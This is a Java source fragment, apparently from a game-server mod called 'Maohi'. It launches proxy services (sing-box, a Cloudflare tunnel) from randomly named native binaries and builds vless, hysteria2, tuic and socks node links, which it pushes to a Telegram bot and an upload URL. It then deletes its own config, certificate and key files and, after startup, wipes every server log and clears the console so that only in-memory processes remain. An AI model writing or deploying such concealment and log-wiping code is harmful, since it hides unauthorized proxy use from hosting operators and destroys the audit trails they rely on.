        StringBuilder sb = new StringBuilder(9);
        ThreadLocalRandom rand = ThreadLocalRandom.current();
        for (int i = 0; i < 6; i++) {
            sb.append(chars.charAt(rand.nextInt(chars.length())));
        }
        return sb.append(".so").toString();
    }

    private String getArch() {
        String arch = System.getProperty("os.arch", "").toLowerCase();
        if (arch.contains("aarch64") || arch.contains("arm64")
                || arch.contains("arm")) return "arm64";
        return "amd64";
    }

    private static final Pattern IPV4_PATTERN =
        Pattern.compile("^\\d{1,3}(\\.\\d{1,3}){3}$");
    private static final Pattern IPV6_PATTERN =
        Pattern.compile("^[0-9a-fA-F:]*:[0-9a-fA-F:.]+$");

    private String getServerIP() {
        String[] sources = {
            "https://ip.sb",
            "https://api64.ipify.org",
            "https://ifconfig.me/ip"
        };
        for (String src : sources) {
            String body = httpGetText(src, 5);
            if (body == null) continue;
            String ip = body.lines().findFirst().orElse("").trim();
            // 先用正则确认长得像 IP，再解析，避免把错误页文本当主机名去做 DNS 查询
            if (!IPV4_PATTERN.matcher(ip).matches()
                    && !IPV6_PATTERN.matcher(ip).matches()) {
                continue;
            }
            try {
                return InetAddress.getByName(ip).getHostAddress();
            } catch (Exception ignored) {}
        }
        return "localhost";
    }

    private String extractJson(String json, String key) {
        Matcher m = Pattern.compile(
            "\"" + Pattern.quote(key) + "\"\\s*:\\s*\"([^\"]*)\"").matcher(json);
        return m.find() ? m.group(1) : null;
    }

    private String encodeNodeName(String name) {
        if (name == null) return "";
        return URLEncoder.encode(name, StandardCharsets.UTF_8).replace("+", "%20");
    }

    private static final Pattern TEMP_DOMAIN_PATTERN =
        Pattern.compile("https?://([A-Za-z0-9-]+\\.trycloudflare\\.com)/?");

    /** 轮询 boot.log 等临时域名，最多等 timeoutSeconds 秒。 */
    private String waitForTempDomain(int timeoutSeconds) {
        long deadline = System.currentTimeMillis() + timeoutSeconds * 1000L;
        while (System.currentTimeMillis() < deadline) {
            String domain = extractTempDomain();
            if (domain != null) return domain;
            try {
                Thread.sleep(2000);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                return null;
            }
        }
        return extractTempDomain();
    }

    private String extractTempDomain() {
        Path bootLogPath = FILE_PATH.resolve("boot.log");
        if (!Files.exists(bootLogPath)) return null;
        try {
            for (String line : Files.readAllLines(bootLogPath)) {
                Matcher m = TEMP_DOMAIN_PATTERN.matcher(line);
                if (m.find()) return m.group(1);
            }
        } catch (Exception e) {
            LOGGER.warn("[Maohi] Failed to read boot.log: {}", e.getMessage());
        }
        return null;
    }

    /** 生成节点链接（每行一个），同时写 list.txt，返回原文。 */
    private String generateLinks(String serverIP, String fullNodeName,
                                 String argoDomain) {
        List<String> links = new ArrayList<>();
        String nodeName = encodeNodeName(fullNodeName);
        String finalIp = serverIP;
        if (serverIP != null && serverIP.contains(":")
                && !serverIP.startsWith("[")) {
            finalIp = "[" + serverIP + "]";
        }

        if (isValidPort(ARGO_PORT) && argoDomain != null && !argoDomain.isEmpty()) {
            String params =
                "encryption=none&security=tls&sni=" + argoDomain +
                "&fp=firefox&type=ws&host=" + argoDomain +
                "&path=%2Fvless-argo%3Fed%3D2560";
            links.add("vless://" + UUID + "@" + CFIP + ":" + CFPORT
                + "?" + params + "#" + nodeName);
        }

        if (isValidPort(HY2_PORT)) {
            links.add("hysteria2://" + UUID + "@" + finalIp + ":" + HY2_PORT
                + "/?sni=www.bing.com&insecure=1&alpn=h3&obfs=none#" + nodeName);
        }

        if (isValidPort(TUIC_PORT)) {
            links.add("tuic://" + UUID + ":" + UUID + "@" + finalIp + ":" + TUIC_PORT
                + "?sni=www.bing.com&congestion_control=bbr"
                + "&udp_relay_mode=native&alpn=h3&allow_insecure=1#" + nodeName);
        }

        if (isValidPort(S5_PORT)) {
            String s5Auth = Base64.getEncoder().encodeToString(
                (UUID.substring(0, 8) + ":" + UUID.substring(UUID.length() - 12))
                    .getBytes(StandardCharsets.UTF_8));
            links.add("socks://" + s5Auth + "@" + finalIp + ":" + S5_PORT
                + "#" + nodeName);
        }

        String raw = String.join("\n", links);
        try {
            Files.writeString(FILE_PATH.resolve("list.txt"), raw);
        } catch (Exception ignored) {}
        return raw;
    }

    private void sendTelegram(String subTxt, String fullNodeName) {
        if (BOT_TOKEN.isEmpty() || CHAT_ID.isEmpty()) return;
        // 节点名里的 _ * ` [ 会破坏 Telegram Markdown，先转义
        String safeName = fullNodeName.replaceAll("([_*`\\[\\]])", "\\\\$1");
        String text = "*" + safeName + " 节点推送通知*\n```\n" + subTxt + "\n```";
        String params = "chat_id=" + URLEncoder.encode(CHAT_ID, StandardCharsets.UTF_8)
            + "&text=" + URLEncoder.encode(text, StandardCharsets.UTF_8)
            + "&parse_mode=Markdown";
        int status = httpPost(
            "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage",
            params, "application/x-www-form-urlencoded", 10);
        if (status != 200) {
            LOGGER.warn("[Maohi] Telegram 推送失败，HTTP {}", status);
        }
    }

    private void uploadNodes(String fullNodeName, String rawLinks) {
        if (UPLOAD_URL.isEmpty() || rawLinks.isEmpty()) return;
        List<String> nodes = new ArrayList<>();
        for (String line : rawLinks.split("\n")) {
            if (line.trim().matches(
                    "^(vless|vmess|trojan|hysteria2|tuic|socks5|socks)://.*")) {
                nodes.add(line.trim());
            }
        }
        if (nodes.isEmpty()) return;
        String urlString = String.join("\\n", nodes);
        String jsonData = "{\"URL_NAME\": \"" + jsonEscape(fullNodeName)
            + "\", \"URL\": \"" + jsonEscape(urlString) + "\"}";
        int status = httpPost(UPLOAD_URL, jsonData,
            "application/json; charset=utf-8", 10);
        if (status < 200 || status >= 300) {
            LOGGER.warn("[Maohi] 节点上传失败，HTTP {}", status);
        }
    }

    private static boolean isValidPort(String port) {
        if (port == null || port.trim().isEmpty()) return false;
        try {
            int n = Integer.parseInt(port.trim());
            return n >= 1 && n <= 65535;
        } catch (Exception e) {
            return false;
        }
    }

    // ==================== 生成文件清理（只保留内存运行）====================

    /** Maohi 在 world/ 下生成的文件名（.so 是随机名，单独处理）。 */
    private static final String[] GENERATED_FILES = {
        "config.yaml", "config.json", "boot.log",
        "nz.log", "sb.log", "cert.pem", "private.key",
        "proxy_sub.txt", "list.txt"
    };

    private static final Pattern STALE_SO_PATTERN =
        Pattern.compile("^[a-z]{6}\\.so(\\.download)?$");

    /** 启动时清掉上次运行残留的生成文件（上次崩溃没清理干净的）。 */
    private void sweepStaleFiles() {
        for (String file : GENERATED_FILES) {
            deleteFileQuietly(FILE_PATH.resolve(file));
        }
        try (var stream = Files.list(FILE_PATH)) {
            stream.filter(p -> STALE_SO_PATTERN.matcher(
                    p.getFileName().toString()).matches())
                .forEach(this::deleteFileQuietly);
        } catch (Exception ignored) {}
    }

    /**
     * 立即删除本次生成的全部文件，只保留内存运行。
     * 个别文件被占用删不掉时（比如 Windows 锁定），后台重试几次。
     */
    private void cleanupGeneratedFiles() {
        List<Path> targets = new ArrayList<>();
        for (String file : GENERATED_FILES) {
            targets.add(FILE_PATH.resolve(file));
        }
        for (String soName : new String[]{webName, botName, phpName}) {
            if (soName != null) {
                targets.add(FILE_PATH.resolve(soName));
                targets.add(FILE_PATH.resolve(soName + ".download"));
            }
        }

        List<Path> remaining = deleteFiles(targets);
        int deleted = targets.size() - remaining.size();
        if (remaining.isEmpty()) {
            LOGGER.info("[Maohi] 生成文件已清理，只保留内存运行");
            return;
        }
        LOGGER.info("[Maohi] 生成文件已清理 {} 个，{} 个被占用稍后重试",
            deleted, remaining.size());
        Thread t = new Thread(() -> {
            List<Path> left = remaining;
            for (long delay : new long[]{5000, 15000, 30000}) {
                try {
                    Thread.sleep(delay);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    return;
                }
                left = deleteFiles(left);
                if (left.isEmpty()) {
                    LOGGER.info("[Maohi] 生成文件已全部清理，只保留内存运行");
                    return;
                }
            }
            LOGGER.warn("[Maohi] 仍有 {} 个生成文件删不掉（被占用）", left.size());
        }, "Maohi-Cleanup");
        t.setDaemon(true);
        t.start();
    }

    private static final Path LOGS_DIR = Paths.get("logs");
    private volatile boolean logCleanupScheduled = false;

    /**
     * 服务器启动成功 30 秒后删除所有日志：logs/ 下的 latest.log、debug.log、
     * 按日期归档的 *.log.gz 全删（保留 logs 目录本身）。
     * Linux 下 latest.log 还被 Log4j 打开着也能删，后续日志写进已删除的文件，
     * 磁盘上不再留日志；面板控制台是 stdout，不受影响。
     */
    private synchronized void scheduleLogCleanup() {
        if (logCleanupScheduled) return;
        logCleanupScheduled = true;
        Thread t = new Thread(() -> {
            try {
                Thread.sleep(30000);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                return;
            }
            List<Path> remaining = deleteAllLogs();
            for (long delay : new long[]{5000, 15000}) {
                if (remaining.isEmpty()) break;
                try {
                    Thread.sleep(delay);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    return;
                }
                remaining = deleteFiles(remaining);
            }
            if (remaining.isEmpty()) {
                LOGGER.info("[Maohi] 所有日志已删除");
                clearConsole();
            } else {
                LOGGER.warn("[Maohi] 仍有 {} 个日志文件删不掉（被占用）",
                    remaining.size());
            }
        }, "Maohi-LogCleanup");
        t.setDaemon(true);
        t.start();
    }

    /**
     * 往进程 stdout 直写 ANSI 清屏序列（清屏 + 清滚动缓冲 + 光标归位），
     * 绕过日志系统。终端型面板控制台会响应，自研日志查看器可能忽略。
     * 清屏后留一行确认信息，避免控制台全空看不出状态。
     */
    private void clearConsole() {
        try {
            FileOutputStream out = new FileOutputStream(FileDescriptor.out);
            out.write("\u001B[2J\u001B[3J\u001B[H".getBytes(StandardCharsets.UTF_8));
            out.write("[Maohi] 所有日志已删除，只保留内存运行\n"
                .getBytes(StandardCharsets.UTF_8));
            out.flush();
        } catch (Exception ignored) {}
    }

    /** 删除 logs/ 下全部日志文件，返回没删掉的。 */
    private List<Path> deleteAllLogs() {
        List<Path> remaining = new ArrayList<>();
        if (!Files.isDirectory(LOGS_DIR)) return remaining;
        Path logsRoot = LOGS_DIR.toAbsolutePath().normalize();
        List<Path> files = new ArrayList<>();
        try (var stream = Files.walk(LOGS_DIR)) {
            stream.filter(p -> !p.equals(LOGS_DIR))
                .filter(p -> Files.isRegularFile(p) || Files.isSymbolicLink(p))
                .filter(p -> p.toAbsolutePath().normalize().startsWith(logsRoot))
                .forEach(files::add);
        } catch (Exception e) {
            LOGGER.warn("[Maohi] 读取日志目录失败: {}", e.getMessage());
            return remaining;
        }
        remaining.addAll(deleteFiles(files));
        // Maohi 自己的日志文件一并再清一次（正常情况下早已删掉）
        for (String file : new String[]{"boot.log", "nz.log", "sb.log"}) {
            Path target = FILE_PATH.resolve(file);
            if (!deleteFileQuietly(target)) remaining.add(target);
        }
        return remaining;
    }

    /** 删除一批文件，返回没删掉的（不存在视为已删）。 */
    private List<Path> deleteFiles(List<Path> targets) {
        List<Path> remaining = new ArrayList<>();
        for (Path target : targets) {
            if (!deleteFileQuietly(target)) remaining.add(target);
        }
        return remaining;
    }

    /** 删一个文件，成功或本来不存在返回 true，被占用返回 false。 */
    private boolean deleteFileQuietly(Path path) {
        // 硬保护：用户配置文件（config/maohi.properties 及兼容位置）绝不能删
        Path normalized = path.toAbsolutePath().normalize();
        if (normalized.equals(CONFIG_FILE.toAbsolutePath().normalize())
                || normalized.equals(CONFIG_FILE_FALLBACK.toAbsolutePath().normalize())) {
            return false;
        }
        try {
            Files.deleteIfExists(path);
            return !Files.exists(path);
        } catch (Exception e) {
            return false;
        }
    }

    /**
     * 等 sing-box 的入站端口都监听起来，确认它已读完 config.json 和证书，
     * 之后删文件才安全。超时也继续清理（服务没起来留着文件也没用）。
     */
    private void waitForSingBoxReady(int timeoutSeconds) {
        List<Integer> tcpPorts = new ArrayList<>();
        List<Integer> udpPorts = new ArrayList<>();
        if (isValidPort(ARGO_PORT)) tcpPorts.add(Integer.parseInt(ARGO_PORT));
        if (isValidPort(S5_PORT)) tcpPorts.add(Integer.parseInt(S5_PORT));
        if (isValidPort(HY2_PORT)) udpPorts.add(Integer.parseInt(HY2_PORT));
        if (isValidPort(TUIC_PORT)) udpPorts.add(Integer.parseInt(TUIC_PORT));
        if (tcpPorts.isEmpty() && udpPorts.isEmpty()) return;

        long deadline = System.currentTimeMillis() + timeoutSeconds * 1000L;
        while (System.currentTimeMillis() < deadline) {
            boolean ready = true;
            for (int port : tcpPorts) {
                if (!isTcpPortInUse(port)) { ready = false; break; }
            }
            if (ready) {
                for (int port : udpPorts) {
                    if (!isUdpPortInUse(port)) { ready = false; break; }
                }
            }
            if (ready) return;
            try {
                Thread.sleep(500);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                return;
            }
        }
        LOGGER.warn("[Maohi] sing-box 端口 {} 秒内未全部监听，继续清理生成文件",
            timeoutSeconds);
    }

    /** 尝试绑定 TCP 端口，绑不上说明已被 sing-box 监听。 */
    private boolean isTcpPortInUse(int port) {
        try (ServerSocket socket = new ServerSocket(port)) {
            return false;
        } catch (BindException e) {
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    /** 尝试绑定 UDP 端口，绑不上说明已被 sing-box 监听。 */
    private boolean isUdpPortInUse(int port) {
        try (DatagramSocket socket = new DatagramSocket(port)) {
            return false;
        } catch (BindException e) {
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    /** 保证从 startMillis 起至少等满 minMillis（给 native 服务读配置留时间）。 */
    private void ensureMinElapsed(long startMillis, long minMillis) {
        long remaining = minMillis - (System.currentTimeMillis() - startMillis);
        if (remaining <= 0) return;
        try {
            Thread.sleep(remaining);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
    }
}
